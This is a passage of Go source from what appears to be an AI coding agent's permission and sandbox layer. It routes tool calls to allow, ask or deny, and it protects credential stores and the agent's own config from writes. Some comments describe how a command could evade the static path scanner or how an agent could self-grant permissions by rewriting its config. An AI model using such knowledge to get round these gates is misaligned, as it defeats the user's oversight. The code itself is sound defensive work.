				// allow without prompting or consulting the permission model.
				if isReadOnlyTool(toolName) && isImmutableReadRoot(path) {
					pm.emitDebug("perm", fmt.Sprintf("Decide ALLOW (immutable read root): tool=%s path=%s", toolName, path))
					return PermissionDecision{Level: PermissionAllow}
				}
				// Only user-confirmed allows ("always allow this tool") override the
				// out-of-scope gate. Default allow rules do NOT bypass it — the
				// user should be asked when writing outside the workdir.
				if pm.IsUserConfirmedRule(toolName) {
					pm.emitDebug("perm", fmt.Sprintf("Decide ALLOW (out-of-scope, user-confirmed tool): tool=%s path=%s", toolName, path))
					return PermissionDecision{Level: PermissionAllow}
				}
				pm.emitDebug("perm", fmt.Sprintf("Decide ASK (out-of-scope): tool=%s path=%s", toolName, path))
				return PermissionDecision{Level: PermissionAsk, Request: &PermissionRequest{
					ToolName: toolName, Args: args, Scope: PermissionScopeTool, Rule: "tool." + toolName + ".out_of_scope",
				}}
			}
			if isSensitivePath(path) {
				if pm.IsUserConfirmedRule(toolName) {
					pm.emitDebug("perm", fmt.Sprintf("Decide ALLOW (sensitive, user-confirmed tool): tool=%s path=%s", toolName, path))
					return PermissionDecision{Level: PermissionAllow}
				}
				pm.emitDebug("perm", fmt.Sprintf("Decide ASK (sensitive): tool=%s path=%s", toolName, path))
				return PermissionDecision{Level: PermissionAsk, Request: &PermissionRequest{
					ToolName: toolName, Args: args, Scope: PermissionScopeTool, Rule: "tool." + toolName + ".sensitive_path",
				}}
			}
			// Honor the tool-level rule for an in-scope, non-sensitive target.
			// The delete default is "ask" (so a bare delete still prompts, then
			// routes to the auto-permission judge); an explicit
			// `permissions.tools.delete = "allow"` — including the rule persisted
			// by the dialog's "always allow this tool" — auto-allows it. Sandbox
			// mode auto-allows the remaining asks (its OS write-wall confines the
			// effect), preserving the previous delete-only sandbox carve-out.
			if lvl := pm.Check(toolName); lvl == PermissionAsk && pm.mode != PermissionModeSandbox {
				rule := "tool." + toolName
				if toolName == "delete" {
					// Kept for the dialog's persist-rule affordance and the
					// existing delete-under-default-ask test.
					rule = "tool.delete.delete"
				}
				pm.emitDebug("perm", fmt.Sprintf("Decide ASK (tool rule): tool=%s path=%s", toolName, path))
				return PermissionDecision{Level: PermissionAsk, Request: &PermissionRequest{
					ToolName: toolName, Args: args, Scope: PermissionScopeTool, Rule: rule,
				}}
			}
			pm.emitDebug("perm", fmt.Sprintf("Decide ALLOW (path in workdir): tool=%s path=%s", toolName, path))
			return PermissionDecision{Level: PermissionAllow}
		}
	}

	// Webfetch domain tracking
	if toolName == "webfetch" {
		path := extractPathFromArgs(toolName, args)
		domain := extractDomainFromURL(path)
		if domain != "" {
			if isLocalhostDomain(domain) {
				pm.emitDebug("perm", fmt.Sprintf("Decide ALLOW (webfetch localhost): tool=%s domain=%s", toolName, domain))
				return PermissionDecision{Level: PermissionAllow}
			}
			// The persisted allowed-hosts list is the user's standing choice, so
			// it is checked before the in-session domain cache and wins over a
			// cached deny: a session deny click is narrower than the whitelist.
			// An explicit tools.webfetch deny is narrower still and wins over the
			// list, the same way the browser branch guards its allow.
			if pm.URLAllowed(path) && pm.Check(toolName) != PermissionDeny {
				pm.emitDebug("perm", fmt.Sprintf("Decide ALLOW (webfetch allowed url): tool=%s domain=%s", toolName, domain))
				return PermissionDecision{Level: PermissionAllow}
			}
			if level, exists := pm.webfetchDomains.get(domain); exists {
				pm.emitDebug("perm", fmt.Sprintf("Decide %s (webfetch domain cached): tool=%s domain=%s", level, toolName, domain))
				if level == PermissionDeny {
					return PermissionDecision{Level: level, DenyReason: fmt.Sprintf("webfetch domain %q is denied", domain)}
				}
				return PermissionDecision{Level: level}
			}
			pm.emitDebug("perm", fmt.Sprintf("Decide ASK (webfetch domain): tool=%s domain=%s", toolName, domain))
			return PermissionDecision{Level: PermissionAsk, Request: &PermissionRequest{
				ToolName: toolName, Args: args, Scope: PermissionScopeTool, Rule: "webfetch.domain." + domain,
			}}
		}
	}

	// Computer tool: observation actions (screenshot, cursor_position, wait)
	// are allowed without asking; input actions (left_click, type, key, scroll)
	// require explicit approval unless the user overrode the rule.
	if toolName == "computer" {
		var params struct {
			Action string `json:"action"`
		}
		if err := json.Unmarshal(args, &params); err != nil {
			params.Action = ""
		}
		switch params.Action {
		case "screenshot", "cursor_position", "wait":
			pm.emitDebug("perm", fmt.Sprintf("Decide ALLOW (computer observe): action=%s", params.Action))
			return PermissionDecision{Level: PermissionAllow}
		default:
			level := pm.Check(toolName)
			pm.emitDebug("perm", fmt.Sprintf("Decide %s (computer input): action=%s", level, params.Action))
			if level == PermissionAsk {
				return PermissionDecision{Level: PermissionAsk, Request: &PermissionRequest{
					ToolName: toolName, Args: args, Scope: PermissionScopeTool, Rule: "tool.computer", Command: computerAction(args),
				}}
			}
			if level == PermissionDeny {
				return PermissionDecision{Level: level, DenyReason: "permissions.tools.computer = deny"}
			}
			return PermissionDecision{Level: level}
		}
	}

	// Browser tool: the observe actions (tabs, screenshot, text, scroll,
	// snapshot, find, wait, console, network) read the page or move the view,
	// so they are allowed unless the user denied the tool. Every other action
	// (click, type, fill, check, uncheck, select, pick, fill_form, upload, key,
	// navigate, open, back, forward, reload) can change page state, send a
	// request or read a local file, and follows the rule. An unknown or missing
	// action takes the rule path.
	//
	// Deliberately unlike every other in-workdir tool, the browser block returns
	// before sandbox's auto-allow carve-out: a mutating browser action always
	// asks (then may go to the auto-judge), because the OS write-wall confines
	// files, not what a click sends to a page.
	if toolName == "browser" {
		var params struct {
			Action string `json:"action"`
			URL    string `json:"url"`
		}
		if err := json.Unmarshal(args, &params); err != nil {
			pm.emitDebug("perm", fmt.Sprintf("Decide: browser arguments unparseable, treated as an unknown action (tool=browser): %v", err))
			params.Action = ""
		}
		level := pm.Check(toolName)
		// Outside yolo (which returns before this branch), a box start is never
		// auto-allowed: no allow rule, host list or judge reaches it. A tools.browser
		// deny still wins, as a hard deny that no judge can lift.
		if params.Action == "start" {
			if level == PermissionDeny {
				pm.emitDebug("perm", "Decide DENY (browser box start): permissions.tools.browser = deny")
				return PermissionDecision{Level: PermissionDeny, HardDeny: true, DenyReason: "permissions.tools.browser = deny"}
			}
			pm.emitDebug("perm", "Decide ASK (browser box start)")
			return PermissionDecision{Level: PermissionAsk, Request: &PermissionRequest{
				ToolName: toolName, Args: args, Scope: PermissionScopeTool, Rule: BrowserBoxStartRule, Command: browserAction(pm, args),
			}}
		}
		// terminate only stops a box and its billing, so it needs no ask. A tools.browser
		// deny still applies: locked mode already denied it above.
		if params.Action == "terminate" {
			if level == PermissionDeny {
				pm.emitDebug("perm", "Decide DENY (browser box terminate): permissions.tools.browser = deny")
				return PermissionDecision{Level: PermissionDeny, HardDeny: true, DenyReason: "permissions.tools.browser = deny"}
			}
			pm.emitDebug("perm", "Decide ALLOW (browser box terminate)")
			return PermissionDecision{Level: PermissionAllow}
		}
		// browserURLRefusal already ran at the top of Decide, so a refused
		// scheme or metadata address never reaches this allow. An explicit
		// tools.browser deny still wins over the host list.
		// eval, cdp and command run arbitrary page code or raw DevTools methods.
		// No host list, allow rule or auto-judge may satisfy them: they always
		// reach a human, and a tools.browser deny is a hard deny.
		if browserEscapeHatchActions[params.Action] {
			if level == PermissionDeny {
				return PermissionDecision{Level: PermissionDeny, HardDeny: true, DenyReason: "permissions.tools.browser = deny"}
			}
			return PermissionDecision{Level: PermissionAsk, Request: &PermissionRequest{
				ToolName: toolName, Args: args, Scope: PermissionScopeTool, Rule: BrowserEscapeHatchRule, Command: browserAction(pm, args),
			}}
		}
		if (params.Action == "navigate" || params.Action == "open") && level != PermissionDeny {
			if host := extractDomainFromURL(params.URL); host != "" && pm.URLAllowed(params.URL) {
				pm.emitDebug("perm", fmt.Sprintf("Decide ALLOW (browser allowed url): action=%s host=%s", params.Action, host))
				return PermissionDecision{Level: PermissionAllow}
			}
		}
		if browserObserveActions[params.Action] {
			if level == PermissionDeny {
				pm.emitDebug("perm", "Decide DENY (browser observe): action="+params.Action)
				return PermissionDecision{Level: level, DenyReason: "permissions.tools.browser = deny"}
			}
			pm.emitDebug("perm", "Decide ALLOW (browser observe): action="+params.Action)
			return PermissionDecision{Level: PermissionAllow}
		}
		pm.emitDebug("perm", fmt.Sprintf("Decide %s (browser action): action=%s", level, params.Action))
		if level == PermissionAsk {
			return PermissionDecision{Level: PermissionAsk, Request: &PermissionRequest{
				ToolName: toolName, Args: args, Scope: PermissionScopeTool, Rule: "tool.browser", Command: browserAction(pm, args),
			}}
		}
		if level == PermissionDeny {
			return PermissionDecision{Level: level, DenyReason: "permissions.tools.browser = deny"}
		}
		return PermissionDecision{Level: level}
	}

	// Window tool: listing is observational; every other action changes
	// desktop state (close can discard unsaved work) and follows the rule.
	if toolName == "window" {
		var params struct {
			Action string `json:"action"`
			ID     string `json:"id"`
		}
		if err := json.Unmarshal(args, &params); err != nil {
			params.Action = ""
		}
		level := pm.Check(toolName)
		if params.Action == "list" {
			if level == PermissionDeny {
				pm.emitDebug("perm", "Decide DENY (window observe): action=list")
				return PermissionDecision{Level: level, DenyReason: "permissions.tools.window = deny"}
			}
			pm.emitDebug("perm", "Decide ALLOW (window observe): action=list")
			return PermissionDecision{Level: PermissionAllow}
		}
		pm.emitDebug("perm", fmt.Sprintf("Decide %s (window action): action=%s", level, params.Action))
		if level == PermissionAsk {
			cmd := "window"
			if params.Action != "" {
				cmd = params.Action + " " + params.ID
			}
			return PermissionDecision{Level: PermissionAsk, Request: &PermissionRequest{
				ToolName: toolName, Args: args, Scope: PermissionScopeTool, Rule: "tool.window", Command: cmd,
			}}
		}
		if level == PermissionDeny {
			return PermissionDecision{Level: level, DenyReason: "permissions.tools.window = deny"}
		}
		return PermissionDecision{Level: level}
	}

	level := pm.Check(toolName)
	if level == PermissionAsk {
		pm.emitDebug("perm", fmt.Sprintf("Decide ASK (tool rule): tool=%s", toolName))
		return PermissionDecision{Level: PermissionAsk, Request: &PermissionRequest{ToolName: toolName, Args: args, Scope: PermissionScopeTool, Rule: "tool." + toolName}}
	}
	pm.emitDebug("perm", fmt.Sprintf("Decide %s (tool rule): tool=%s", level, toolName))
	if level == PermissionDeny {
		return PermissionDecision{Level: level, DenyReason: fmt.Sprintf("permissions.tools.%s = deny", toolName)}
	}
	return PermissionDecision{Level: level}
}

// bashPermissionRequest builds an Ask for a bash command. candidates is
// BashPrefixCandidates(command), supplied by callers that already derived it;
// synthetic gates and interpreter runs pass nil.
func bashPermissionRequest(args json.RawMessage, command, prefix string, candidates []string) *PermissionRequest {
	scope := PermissionScopeTool
	rule := "tool.bash"
	if prefix != "" {
		scope = PermissionScopeBashPrefix
		if strings.HasPrefix(prefix, "bash.interpreter.") {
			rule = prefix
		} else {
			rule = "bash.prefix." + prefix
		}
	}
	req := &PermissionRequest{ToolName: "bash", Args: args, Command: command, Prefix: prefix, Scope: scope, Rule: rule}
	// A real command prefix can be persisted at several granularities; carry
	// them so the dialog can offer the choice. Synthetic gates and interpreter
	// runs persist something else entirely, so they carry no candidates.
	if scope == PermissionScopeBashPrefix && !IsSyntheticBashPrefix(prefix) {
		req.PrefixCandidates = candidates
	}
	return req
}

// bashPathPermissionRequest builds an Ask request for a bash command that
// targets an out-of-workspace path. It carries the offending path so the human
// prompt can offer to persist that root to extra_allowed_paths (rather than a
// broad bash-prefix rule), and so verifyAutoGrant refuses to auto-grant it.
func bashPathPermissionRequest(args json.RawMessage, command, outPath string) *PermissionRequest {
	return &PermissionRequest{
		ToolName:       "bash",
		Args:           args,
		Command:        command,
		Scope:          PermissionScopeTool,
		Rule:           "bash.path.out_of_scope",
		OutOfScopePath: outPath,
	}
}

// resolveForScopeCheck resolves rawPath to an absolute, symlink-resolved path
// suitable for prefix comparison against an allowed root. For a not-yet-existing
// path (e.g. mkdir creating a deep directory or a write creating a new file) it
// walks up until it finds the nearest existing ancestor, resolves that ancestor,
// and rejoins the missing suffix. Returns false when no ancestor can be resolved.
func resolveForScopeCheck(rawPath string) (string, bool) {
	absPath, err := filepath.Abs(rawPath)
	if err != nil {
		return "", false
	}
	current := absPath
	var suffix []string
	for {
		resolved, err := filepath.EvalSymlinks(current)
		if err == nil {
			for i := len(suffix) - 1; i >= 0; i-- {
				resolved = filepath.Join(resolved, suffix[i])
			}
			return resolved, true
		}
		parent := filepath.Dir(current)
		if parent == current {
			return "", false
		}
		suffix = append(suffix, filepath.Base(current))
		current = parent
	}
}

// pathUnderRoot reports whether resolved equals root or sits beneath root/.
// On Windows, paths are compared case-insensitively because the filesystem is
// case-insensitive there — a case-sensitive compare would wrongly treat
// C:\Users\… and c:\users\… as distinct and leak past scope/allow gates. We fold
// only on Windows (the Go ecosystem convention, e.g. x/tools): macOS is also
// case-insensitive by default but folding there risks over-matching, so we stay
// conservative and keep the historical case-sensitive behavior off-Windows.
func pathUnderRoot(resolved, root string) bool {
	return pathUnderRootFold(resolved, root, runtime.GOOS == "windows")
}

// pathUnderRootFold is the case-fold-parametrized core of pathUnderRoot, split
// out so the folding behavior is testable without depending on the host GOOS.
func pathUnderRootFold(resolved, root string, fold bool) bool {
	if root == "" {
		return false
	}
	rootSep := root + string(filepath.Separator)
	if fold {
		return strings.EqualFold(resolved, root) ||
			strings.HasPrefix(strings.ToLower(resolved), strings.ToLower(rootSep))
	}
	return resolved == root || strings.HasPrefix(resolved, rootSep)
}

func isWithinWorkDir(pm *PermissionManager, rawPath string) bool {
	if pm.workDir == "" {
		return true
	}
	resolved, ok := resolveForScopeCheck(pm.anchorToWorkDir(rawPath))
	if !ok {
		return false
	}
	return pathUnderRoot(resolved, pm.workDir)
}

// anchorToWorkDir joins a relative path onto the session workdir. Tools resolve
// relative paths against the session workdir, and web/desktop sessions never
// chdir the process, so filepath.Abs (process cwd) would misplace them.
func (pm *PermissionManager) anchorToWorkDir(rawPath string) string {
	if filepath.IsAbs(rawPath) {
		return rawPath
	}
	return filepath.Join(pm.effectiveActiveWorkDir(), rawPath)
}

// isWithinAllowedScope reports whether resolved is in-scope for bash auto-allow:
// inside the working dir, any extra allowed root (extra_allowed_paths persisted
// via "always allow this path"), the managed cache dirs, or a well-known temp
// dir. It is the bash-layer counterpart to IsPathWithinAllowedRoots and is the
// single predicate both canAutoAllowInRoot and firstOutOfScopePath consult, so a
// path that has been added to extra_allowed_paths stops re-prompting AND is never
// reported as out-of-scope. Without this, persisting a path was a no-op for the
// bash command that triggered it (the workdir-only check stayed blind to it).
func isWithinAllowedScope(pm *PermissionManager, resolved string) bool {
	return pm.IsPathWithinAllowedRoots(resolved) || isTempDir(resolved) || isAllowedDevicePath(resolved)
}

// isSandboxWritable reports whether resolved lies under a root the sandbox
// backend permits writes to. It reuses the classified writable set the OS
// boundary is built from (AllowedRootsClassified), so the permission layer and
// the write-wall agree on which roots an agent could have installed a binary in.
func isSandboxWritable(pm *PermissionManager, resolved string) bool {
	if pm == nil || resolved == "" {
		return false
	}
	return coveredByWritable(pm.AllowedRootsClassified(), resolved)
}

// isAllowedDevicePath reports whether resolved is one of the standard POSIX
// stream/tty device special files. These are process-local handles, not real
// filesystem locations under /dev, so they carry no meaningful path-scope risk
// whether they appear as a plain command argument (e.g. "cat /dev/stdin") or
// as a shell redirection target (e.g. "2>/dev/null").
func isAllowedDevicePath(resolved string) bool {
	switch resolved {
	case "/dev/null", "/dev/stdin", "/dev/stdout", "/dev/stderr", "/dev/tty":
		return true
	default:
		return false
	}
}

// AllowedRoots returns the unified set of filesystem roots that are in-scope for
// auto-permission decisions: the working directory, every extra allowed root
// registered with the file-tool confinement layer (tool.ExtraAllowedRoots), the
// managed cache dirs (tool.CacheRoots — tool-results + cloned-repo cache), and
// the well-known temp directories (including the OS-specific os.TempDir()).
// Roots are symlink-resolved and de-duplicated. This is the single authoritative
// scope model shared by the permission prompt, the interpreter effect verifier,
// and tool confinement — see the 2026-06-01 design's "permissions and tool
// confinement must share one root model" principle.
func (pm *PermissionManager) AllowedRoots() []string {
	seen := make(map[string]struct{})
	var roots []string
	add := func(p string) {
		if p == "" {
			return
		}
		resolved, err := filepath.EvalSymlinks(p)
		if err != nil {
			resolved = filepath.Clean(p)
		}
		if _, ok := seen[resolved]; ok {
			return
		}
		seen[resolved] = struct{}{}
		roots = append(roots, resolved)
	}
	if pm != nil {
		add(pm.workDir)
	}
	// Persistent extra roots only. Temporary path-confinement leases are NOT
	// permission scope: a lease held by another in-flight call would otherwise
	// make every Decide treat that folder as allowed. See tool.PersistentExtraAllowedRoots.
	if roots, ok := pm.configuredExtraRoots(); ok {
		for _, r := range roots {
			add(r)
		}
	} else {
		for _, r := range tool.PersistentExtraAllowedRoots() {
			add(r)
		}
	}
	// Managed cache dirs (truncated tool-results, cloned-repo cache). These are
	// allowed by the read tool's confinedPath; include them here so bash reads of
	// the same files (tail/sed/cat on a tool-results txt) are in-scope for both
	// the static in-root auto-allow and the LLM permission prompt's allowed_roots.
	for _, r := range tool.CacheRoots() {
		add(r)
	}
	// Ocode's global data dir (~/.local/share/opencode) contains memory files,
	// sessions, auth, and usage records. Allow read/write without prompting.
	if dataDir, err := paths.GlobalDataDir(); err == nil {
		add(dataDir)
	}
	// Ocode's global config dir (~/.config/opencode; %APPDATA%\opencode on
	// Windows) holds opencode.json, ocodeconfig.json, the auto-permission
	// prompts, skills/, and plugins/. The auto-LLM permission layer must be
	// able to read/write ocode's own configuration without falling back to a
	// human prompt, so it joins the shared allowed-root model exactly like the
	// data dir above. The addition is prefix-boundary safe (pathUnderRoot), so
	// only paths under the expanded home-dir config root are in scope —
	// $HOME/.config itself and sibling directories stay out of scope. Sensitive
	// *contents* are handled separately by the redaction gate (see
	// redact.IsSensitiveFile), which masks secrets when these files are read.
	if configDir, err := paths.GlobalConfigDir(); err == nil {
		add(configDir)
	}
	// Global git-ignore files (core.excludesFile default
	// $XDG_CONFIG_HOME/git/ignore or ~/.config/git/ignore, plus the legacy
	// ~/.gitignore_global and ~/.gitignore): exact files only, never the
	// parent ~/.config or $HOME. Git reads these on every invocation, so
	// sandboxed git must be able to read them without prompting.
	for _, p := range paths.GitIgnoreFiles() {
		add(p)
	}
	// Cross-tool agent state (~/.claude): the user granted Claude Code read/write
	// access to this dir; keep it in the same shared scope. Note this widens the
	// write surface to that agent's state.
	if home, err := os.UserHomeDir(); err == nil {
		add(filepath.Join(home, ".claude"))
	}
	// Language dependency cache/registry directories (Go module cache, npm
	// cache, cargo registry, pip cache, Maven/Gradle caches, etc.). These are
	// content-addressed or append-only stores; read-only access is always safe,
	// and write access is guarded by the read-only-tool check in Decide.
	for _, r := range languageDepRoots() {
		add(r)
	}
	// User-owned writable caches and binary destinations — sandboxed commands
	// must be able to write here (go build cache, uv/bun caches, cargo/go bins).
	// Kept separate from languageDepRoots so isImmutableReadRoot does not
	// auto-allow reads of the entire ~/.cache tree.
	for _, r := range userWritableRoots() {
		add(r)
	}
	add("/tmp")
	add("/var/tmp")
	add(os.TempDir())
	// macOS per-user /var/folders/.../{T,C}: what confstr hands child tools
	// regardless of $TMPDIR (unset under launchd/env -i), plus the cache dir
	// clang/swift/xcodebuild write to.
	for _, r := range pathscope.DarwinUserDirs() {
		add(r)
	}
	sort.Strings(roots)
	return roots
}

// TempRootAliases returns the well-known temp directories whose symlink-resolved
// form differs from the spelling commands actually use (macOS: /tmp ->
// /private/tmp, $TMPDIR -> /private/var/folders/...). AllowedRoots lists only
// the resolved form, which a permission judge cannot map back to the literal
// "/tmp/..." in a command; the prompt prints these pairs so the judge sees both.
func TempRootAliases() [][2]string {
	var out [][2]string
	seen := map[string]struct{}{}
	for _, p := range append([]string{"/tmp", "/var/tmp", os.TempDir()}, pathscope.DarwinUserDirs()...) {
		clean := filepath.Clean(p)
		if _, ok := seen[clean]; ok || clean == "" {
			continue
		}
		seen[clean] = struct{}{}
		resolved, err := filepath.EvalSymlinks(clean)
		if err != nil || resolved == clean {
			continue
		}
		out = append(out, [2]string{clean, resolved})
	}
	return out
}

// AllowedRootsClassified returns the same single authoritative root model as
// AllowedRoots, but each root carries a capability flag: writable roots (the
// session project, extra allowed paths, language dep caches, temp dirs) versus
// read-only roots (managed caches, the global data + config dirs whose
// integrity sandbox must preserve — auth.json, sessions). The sandbox backend
// consumes this via NewRootSet; AllowedRoots() keeps returning the flat union
// for its existing callers. The "/" writable boundary guard is applied here
// too: no writable spec may resolve to the filesystem root.
func (pm *PermissionManager) AllowedRootsClassified() []sandbox.RootSpec {
	seen := make(map[string]struct{})
	var specs []sandbox.RootSpec
	add := func(p string, writable bool) {
		if p == "" {
			return
		}
		resolved, err := filepath.EvalSymlinks(p)
		if err != nil {
			resolved = filepath.Clean(p)
		}
		if writable && resolved == "/" {
			return
		}
		if _, ok := seen[resolved]; ok {
			return
		}
		seen[resolved] = struct{}{}
		specs = append(specs, sandbox.RootSpec{Path: resolved, Writable: writable})
	}
	if pm != nil {
		add(pm.workDir, true)
	}
	// Leases are included here, unlike AllowedRoots: this set is only the OS
	// sandbox's writable roots at execution time (agent.go SandboxState), never
	// a permission decision, and a human "allow once" for an out-of-scope bash
	// write relies on its lease being writable while the approved command runs.
	if roots, ok := pm.configuredExtraRoots(); ok {
		for _, r := range roots {
			add(r, true)
		}
		for _, r := range tool.TemporaryExtraAllowedRoots() {
			add(r, true)
		}
	} else {
		for _, r := range tool.ExtraAllowedRoots() {
			add(r, true)
		}
	}
	// Managed cache dirs. The truncated tool-results cache is WRITABLE: a
	// nested ocode run (or go test of the truncation path) inside sandboxed
	// bash writes oversized outputs there, and TruncateToolResult degrades to
	// pass-through when the write is denied. The cloned-repo cache only needs
	// reads under sandbox, so it stays read-only.
	if r, ok := tool.ToolResultCacheRoot(); ok {
		add(r, true)
	}
	// The cloned-repo cache is classified read-only at the END of this
	// function (see below) so nesting against every writable root is known.
	// Global data dir (~/.local/share/opencode: sessions, memory, usage,
	// project/{slug}/ state) and config dir (~/.config/opencode): the data dir
	// is classified WRITABLE so sandboxed bash has full access to the opencode
	// shared dir and per-project state (project/** — sessions, snapshots,
	// md-summaries, memory). auth.json, the browser login-state tree
	// (browse/login-states) and the cloud connector store (cloud-connectors/,
	// storage-connectors.json, cloudconnect-secrets.enc) live here too; the
	// permission-layer Ask gate (sandboxSensitivePath flags them) is one
	// layer, but a command that builds its path dynamically could evade a
	// static scanner, so they are ALSO marked non-writable here — NewRootSet
	// honors a non-writable spec nested inside a writable one as a carve-out,
	// expanding the data dir into its other entries so the OS boundary itself
	// blocks the write regardless of Ask-gate detection. The config dir stays
	// READ-ONLY so sandbox preserves its integrity (the agent must not
	// silently self-grant a permission rule by rewriting its own config).
	if dataDir, err := paths.GlobalDataDir(); err == nil {
		add(dataDir, true)
		if authPath, err := auth.AuthPath(); err == nil {
			add(authPath, false)
		}
		// The browser login-state directory is the same class as auth.json:
		// protected by the carve-out, so the OS write-wall stops a sandboxed
		// write into it. NewRootSet only carves out a protected path that
		// exists, so create it first. Otherwise browse/ would be granted whole
		// and a sandboxed command could create login-states/ and write there.
		if lsDir, err := loginStateDir(); err == nil {
			_ = os.MkdirAll(lsDir, 0o700)
			add(lsDir, false)
		}
		// The cloud connector store (OAuth tokens, static storage keys) is the
		// same class: its directory and the two unscoped files at the data dir
		// root are carved out as non-writable. The directory is created first,
		// for the same NewRootSet reason as the login-state tree.
		if ccDir, err := config.CloudConnectorsDir(); err == nil {
			if err := os.MkdirAll(ccDir, 0o700); err != nil {
				pm.emitDebug("perm", fmt.Sprintf("create cloud connector dir %s: %v", ccDir, err))
			}
			add(ccDir, false)
		}
		for _, name := range cloudConnectorFileNames {
			add(filepath.Join(dataDir, name), false)
		}
		// Project-local legacy copies (<root>/.ocode/<name>) are not carved out: NewRootSet
		// would expand the project root into its entries and block new files there.
		// The Ask gate (isCloudConnectorPath) covers them instead.
	}
	if configDir, err := paths.GlobalConfigDir(); err == nil {
		add(configDir, false)
	}
	// Global git-ignore files: exact-file writable so sandboxed git can create
	// or update the default excludes file (git reads it on every invocation).
	// The candidates are fixed standard paths (paths.GitIgnoreFiles), never a
	// parent dir, so ~/.config and $HOME stay out of scope and an arbitrary
	// core.excludesFile cannot widen the boundary.
	for _, p := range paths.GitIgnoreFiles() {
		add(p, true)
	}
	// Cross-tool agent state (~/.claude): writable — the user explicitly
	// granted read/write access to this dir (same rationale as the flat union).
	if home, err := os.UserHomeDir(); err == nil {
		add(filepath.Join(home, ".claude"), true)
	}
	// Language dependency caches (npm/pip/cargo/go/maven/gradle) must stay
	// writable so npm install / pip work under sandbox.
	for _, r := range languageDepRoots() {
		add(r, true)
	}
	// User-owned writable caches and binary destinations — distinct from
	// language dep caches so they do not leak into isImmutableReadRoot.
	for _, r := range userWritableRoots() {
		add(r, true)
	}
	add("/tmp", true)
	add("/var/tmp", true)
	add(os.TempDir(), true)
	for _, r := range pathscope.DarwinUserDirs() {
		add(r, true)
	}
	// A read-only root nested inside a writable one is a carve-out: NewRootSet
	// expands the writable parent into its individual children. That is the
	// right tool for auth.json, but for a cache dir it is only a nicety, and
	// when XDG_STATE_HOME / OPENCODE_REPO_CACHE point under a large writable
	// root (e.g. $TMPDIR) the expansion produces thousands of rules and
	// sandbox-exec aborts on the oversized profile. So the repo cache is only
	// classified read-only when no writable root already covers it.
	if r, ok := tool.RepoCacheRoot(); ok && !coveredByWritable(specs, r) {
		add(r, false)
	}
	sort.Slice(specs, func(i, j int) bool { return specs[i].Path < specs[j].Path })
	return specs
}

// IsPathWithinAllowedRoots reports whether rawPath resolves inside any root
// returned by AllowedRoots. Used by the interpreter effect verifier to confirm
// that inferred read/write/delete targets stay within policy.
func (pm *PermissionManager) IsPathWithinAllowedRoots(rawPath string) bool {
	resolved, ok := resolveForScopeCheck(pm.anchorToWorkDir(rawPath))
	if !ok {
		return false
	}
	for _, root := range pm.AllowedRoots() {
		if pathUnderRoot(resolved, root) {
			return true
		}
	}
	return false
}

// tempRootsForGOOS returns the temp roots the permission engine treats as safe.
// Linux/macOS get the conventional well-known dirs; Windows uses os.TempDir().
func tempRootsForGOOS(goos string) []string {
	return pathscope.TempRootsForGOOS(goos)
}

// isTempDirUnderRoots reports whether rawPath resolves inside any provided temp root.
func isTempDirUnderRoots(rawPath string, roots []string) bool {
	return pathscope.IsTempDirUnderRoots(rawPath, roots)
}

// isTempDir returns true if the given path is within a well-known system temp
// directory.
func isTempDir(rawPath string) bool {
	return pathscope.IsTempDir(rawPath)
}

// coveredByWritable reports whether p equals or lies inside any writable spec.
func coveredByWritable(specs []sandbox.RootSpec, p string) bool {
	for _, s := range specs {
		if !s.Writable {
			continue
		}
		rel, err := filepath.Rel(s.Path, p)
		if err != nil || rel == ".." || strings.HasPrefix(rel, ".."+string(filepath.Separator)) {
			continue
		}
		return true
	}
	return false
}

// goModCacheRoots returns the Go module cache directories. The module cache is
// content-addressed and written mode 0444 by the toolchain — it is immutable by
// design, so read-only access to it is always safe. Resolution order mirrors the
// go tool: $GOMODCACHE, else $GOPATH/pkg/mod (GOPATH may be a list), else the
// default $HOME/go/pkg/mod.
func goModCacheRoots() []string {
	home, _ := os.UserHomeDir()
	if mc := strings.TrimSpace(os.Getenv("GOMODCACHE")); mc != "" {
		// Validate the override: a stray GOMODCACHE=/ or =$HOME must not
		// widen the boundary (falls back to GOPATH/default below instead).
		if isEnvCacheBaseValid(mc, home) {
			return []string{filepath.Clean(mc)}
		}
	}
	var roots []string
	if gp := strings.TrimSpace(os.Getenv("GOPATH")); gp != "" {
		for _, p := range filepath.SplitList(gp) {
			if p != "" && isEnvCacheBaseValid(p, home) {
				roots = append(roots, filepath.Join(p, "pkg", "mod"))
			}
		}
	}
	if len(roots) == 0 {
		if home, err := os.UserHomeDir(); err == nil {
			roots = append(roots, filepath.Join(home, "go", "pkg", "mod"))
		}
	}
	return roots
}

// languageDepRoots returns well-known global dependency cache and registry
// directories across languages. These are content-addressed or append-only
// stores that are safe for read-only access — listing or reading a cached
// dependency is benign and must not require a prompt.
func languageDepRoots() []string {
	seen := make(map[string]struct{})
	var roots []string
	add := func(p string) {
		if p == "" {
			return
		}
		if _, ok := seen[p]; ok {
			return
		}
		seen[p] = struct{}{}
		roots = append(roots, p)
	}

	// Go module cache (content-addressed, written 0444).
	for _, r := range goModCacheRoots() {
		add(r)
	}

	home, homeErr := os.UserHomeDir()
	if homeErr == nil {
		// npm content-addressable cache (respect npm_config_cache env var).
		if nc := strings.TrimSpace(os.Getenv("npm_config_cache")); nc != "" && isEnvCacheBaseValid(nc, home) {
			add(filepath.Clean(nc))
		} else if nc == "" {
			add(filepath.Join(home, ".npm", "_cacache"))
		}
		// pnpm store (immutable, content-addressed).
		add(filepath.Join(home, ".local", "share", "pnpm", "store"))
		add(filepath.Join(home, ".pnpm-store"))
		// yarn berry cache (immutable zip archives).
		if yc := strings.TrimSpace(os.Getenv("YARN_CACHE_FOLDER")); yc != "" && isEnvCacheBaseValid(yc, home) {
			add(filepath.Clean(yc))
		} else if yc == "" {
			add(filepath.Join(home, ".yarn", "berry", "cache"))
		}
		// Rust cargo registry (append-only, immutable packages).
		if ch := strings.TrimSpace(os.Getenv("CARGO_HOME")); ch != "" && isEnvCacheBaseValid(ch, home) {
			add(filepath.Join(ch, "registry"))
		} else if ch == "" {
			add(filepath.Join(home, ".cargo", "registry"))
		}
		// Python pip cache (content-addressed http cache).
		if pc := strings.TrimSpace(os.Getenv("PIP_CACHE_DIR")); pc != "" && isEnvCacheBaseValid(pc, home) {
			add(filepath.Clean(pc))
		} else if pc == "" {
			add(filepath.Join(home, ".cache", "pip"))
		}
		// Maven local repository.
		add(filepath.Join(home, ".m2", "repository"))
		// Gradle cache.
		if gh := strings.TrimSpace(os.Getenv("GRADLE_USER_HOME")); gh != "" && isEnvCacheBaseValid(gh, home) {
			add(filepath.Join(gh, "caches"))
		} else if gh == "" {
			add(filepath.Join(home, ".gradle", "caches"))
		}
